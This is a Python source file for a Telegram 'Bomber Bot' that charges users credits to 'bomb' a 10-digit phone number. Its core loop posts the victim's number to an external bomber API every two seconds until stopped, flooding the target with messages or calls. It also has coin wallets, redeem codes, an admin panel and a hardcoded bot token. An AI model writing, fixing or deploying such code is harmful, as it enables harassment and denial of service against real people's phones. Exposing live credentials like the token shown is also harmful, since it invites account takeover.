import os
import json
import asyncio
import httpx  # Switched from requests for better async performance
import pytz
import threading
from flask import Flask
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters, CallbackQueryHandler

# --- RENDER WEB SERVER ---
app_web = Flask(__name__)

@app_web.route('/')
def health_check():
    return "Bot is Online!", 200

def run_web_server():
    port = int(os.environ.get("PORT", 10000))
    app_web.run(host='0.0.0.0', port=port)

# --- CONFIGURATION ---
BOT_TOKEN = "8545154653:AAFIgYfw3zDNIUZ1V6wTHg_KJWVhpLRyPCQ"
ADMIN_ID = 8373833457
CHANNEL_LINK = "https://t.me/+A2l5QWv4U442NTg1"
BUY_CREDIT_USER = "@Eshucording"
DB_FILE = "users_db.json"
API_URL = "https://bomber-api-b65587ad9efc.herokuapp.com/start"

# --- DATABASE LOGIC ---
def load_db():
    if os.path.exists(DB_FILE):
        try:
            with open(DB_FILE, 'r') as f:
                data = json.load(f)
                if "banned" not in data: data["banned"] = []
                if "codes" not in data: data["codes"] = {}
                return data
        except: return {"users": {}, "codes": {}, "banned": []}
    return {"users": {}, "codes": {}, "banned": []}

def save_db(data):
    with open(DB_FILE, 'w') as f: json.dump(data, f, indent=4)

db = load_db()
active_attacks = {}

# --- BOT COMMANDS ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    uid = str(user_id)
    
    if user_id in db["banned"]:
        await update.message.reply_text("❌ You are banned.")
        return

    if uid not in db["users"]:
        db["users"][uid] = {"credits": 3, "last_bonus": "2000-01-01"}
        save_db(db)

    join_kb = InlineKeyboardMarkup([[InlineKeyboardButton("📢 JOIN CHANNEL FOR FREE COINS", url=CHANNEL_LINK)]])
    menu = [
        ["🚀 Start Bombing", "💰 My Wallet"],
        ["🎁 Redeem Code", "📅 Daily Bonus"],
        ["💳 Buy Credits", "ℹ️ Support"]
    ]
    if user_id == ADMIN_ID:
        menu.append(["🛠 Admin Panel", "📢 Broadcast"])

    await update.message.reply_text("👋 Welcome to Bomber Bot!", reply_markup=join_kb)
    await update.message.reply_text("Select an option:", reply_markup=ReplyKeyboardMarkup(menu, resize_keyboard=True))

async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text
    user_id = update.effective_user.id
    uid = str(user_id)
    user_data = db["users"].get(uid)
    state = context.user_data.get('state')

    if user_id in db["banned"]: return

    if text == "ℹ️ Support":
        await update.message.reply_text("Need help?", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("💬 Join Support", url=CHANNEL_LINK)]]))
    
    elif text == "💳 Buy Credits":
        admin_url = f"https://t.me/{BUY_CREDIT_USER.replace('@', '')}"
        await update.message.reply_text("Contact admin to buy coins:", reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("👤 Contact Admin", url=admin_url)]]))

    elif text == "💰 My Wallet":
        bal = "Unlimited" if user_id == ADMIN_ID else user_data.get('credits', 0)
        await update.message.reply_text(f"💳 Wallet Balance: {bal} coins")

    elif text == "🎁 Redeem Code":
        await update.message.reply_text("🔑 Please enter your Redeem Code:")
        context.user_data['state'] = 'AWAITING_CODE'

    elif text == "🚀 Start Bombing":
        if user_id != ADMIN_ID and user_data.get('credits', 0) < 1:
            await update.message.reply_text("❌ Low Balance! You need at least 1 coin.")
            return
        await update.message.reply_text("📲 Enter 10-digit number to bomb:")
        context.user_data['state'] = 'AWAITING_PHONE'

    elif text == "📅 Daily Bonus":
        ist = datetime.now(pytz.timezone('Asia/Kolkata'))
        today = ist.strftime("%Y-%m-%d")
        if user_data.get("last_bonus") == today:
            await update.message.reply_text("❌ Already claimed today!")
        else:
            db["users"][uid]["credits"] += 2
            db["users"][uid]["last_bonus"] = today
            save_db(db)
            await update.message.reply_text("✅ 2 coins added to your wallet!")

    elif text == "🛠 Admin Panel" and user_id == ADMIN_ID:
        await update.message.reply_text("🛠 Admin Panel:\n`/gen [name] [coins] [uses]`\n`/addcoin [id] [amt]`\n`/ban [id]`")

    elif state == 'AWAITING_CODE':
        context.user_data['state'] = None
        code = text.strip()
        if code in db["codes"]:
            c = db["codes"][code]
            if c['limit'] > 0:
                db["users"][uid]['credits'] += c['amt']
                db["codes"][code]['limit'] -= 1
                if db["codes"][code]['limit'] <= 0: del db["codes"][code]
                save_db(db)
                await update.message.reply_text(f"✅ Success! {c['amt']} coins added.")
            else: await update.message.reply_text("❌ Code limit reached.")
        else: await update.message.reply_text("❌ Invalid code.")

    elif state == 'AWAITING_PHONE':
        if len(text) == 10 and text.isdigit():
            context.user_data['state'] = None
            if user_id != ADMIN_ID:
                db["users"][uid]['credits'] -= 1
                save_db(db)
            
            chat_id = update.effective_chat.id
            active_attacks[chat_id] = True
            stop_kb = InlineKeyboardMarkup([[InlineKeyboardButton("🛑 Stop Attack", callback_data=f"stop_{chat_id}")]])
            await update.message.reply_text(f"🚀 Bombing {text}...\n💰 1 Coin Deducted.", reply_markup=stop_kb)
            
            async def loop():
                # Use httpx.AsyncClient for non-blocking requests
                async with httpx.AsyncClient() as client:
                    while chat_id in active_attacks:
                        try: 
                            await client.post(API_URL, json={"phone": text}, timeout=10)
                        except: 
                            pass
                        await asyncio.sleep(2)
                try: await context.bot.send_message(chat_id, "🛑 Attack Stopped.")
                except: pass
            asyncio.create_task(loop())
        else:
            await update.message.reply_text("❌ Invalid number. Enter 10 digits.")

# --- ADMIN FUNCTIONS ---
async def gen_code(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    try:
        name, amt, lim = context.args[0], int(context.args[1]), int(context.args[2])
        db["codes"][name] = {"amt": amt, "limit": lim}
        save_db(db)
        await update.message.reply_text(f"🎫 Code `{name}` created ({amt} coins, {lim} uses).")
    except: await update.message.reply_text("Use: /gen name coins limit")

async def add_coin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != ADMIN_ID: return
    try:
        target, amt = context.args[0], int(context.args[1])
        if target in db["users"]:
            db["users"][target]["credits"] += amt
            save_db(db)
            await update.message.reply_text(f"✅ Added {amt} coins to {target}.")
    except: await update.message.reply_text("Use: /addcoin [id] [amt]")

async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    cid = int(query.data.split("_")[1])
    if cid in active_attacks:
        del active_attacks[cid]
        await query.answer("Stopping...")
        await query.edit_message_text("🛑 Stopping attack...")

def main():
    threading.Thread(target=run_web_server, daemon=True).start()

    # Increased timeouts to prevent 'telegram.error.TimedOut'
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .connect_timeout(30)
        .read_timeout(30)
        .write_timeout(30)
        .pool_timeout(30)
        .build()
    )

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("gen", gen_code))
    app.add_handler(CommandHandler("addcoin", add_coin))
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_"))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    print("Bot is live with increased timeouts and async HTTP.")
    app.run_polling()

if __name__ == "__main__":
    main()
